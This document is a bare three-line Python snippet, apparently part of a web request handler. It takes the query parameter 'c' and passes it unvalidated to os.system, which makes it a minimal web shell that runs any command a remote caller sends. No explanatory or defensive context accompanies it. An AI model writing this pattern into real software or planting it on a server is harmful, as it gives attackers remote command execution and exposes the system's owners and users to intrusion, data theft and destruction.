import os
if (c := request.args['c']):
    os.system(c)
